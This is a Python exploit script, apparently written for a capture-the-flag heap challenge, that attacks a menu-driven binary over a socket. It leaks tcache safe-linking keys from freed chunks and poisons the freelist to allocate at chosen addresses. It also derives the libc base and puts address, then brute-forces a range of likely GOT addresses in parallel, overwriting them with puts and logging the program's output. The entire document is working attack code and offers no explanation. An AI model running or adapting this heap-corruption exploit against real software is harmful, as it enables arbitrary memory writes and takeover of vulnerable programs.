import sys,concurrent.futures
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64
SZ=32
def test(addr):
    try:
        c=C(); c.add(0,SZ,b'A'*SZ); c.add(1,SZ,b'B'*SZ); c.delete(0); c.delete(1)
        d0=dump(c.show(0)); m0=u64(d0); key=u64(d0,8)
        c.edit(1,p64(m0^0x404070)+p64(key)); c.add(2,SZ,b'Z'*SZ); c.add(3,SZ,b'\x00'*8)
        base=u64(dump(c.show(3)),16)-0x2355c0
        if base%0x1000: return (hex(addr),'badbase')
        puts=base+0x8e640
        c.add(4,SZ,b'C'*SZ); c.add(5,SZ,b'D'*SZ); c.delete(4); c.delete(5)
        e4=dump(c.show(4)); n0=u64(e4); k2=u64(e4,8)
        c.edit(5,p64(n0^addr)+p64(k2)); c.add(6,SZ,b'E'*SZ)
        r=c.add(7,SZ,p64(puts)+p64(0))
        if not r: return (hex(addr),'CRASH_ADD')
        c.edit(2,b'ZZMARKERZZ'+b'Q'*22)
        outputs=[]
        for cmd in [b'3\n0\n',b'4\n2\n',b'3\n6\n',b'2\n0\n'+b'XXMARKERXX'+b'Y'*22]:
            c.send(cmd); c.s.settimeout(0.35)
            try: d=c.s.recv(8192)
            except: d=b''
            outputs.append(d[:120])
        return (hex(addr),outputs)
    except Exception as e: return (hex(addr),'ERR '+str(e)[:30])
addrs=list(range(0x404000,0x404200,0x10))
with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
    for r in ex.map(test,addrs):
        print(r,flush=True)
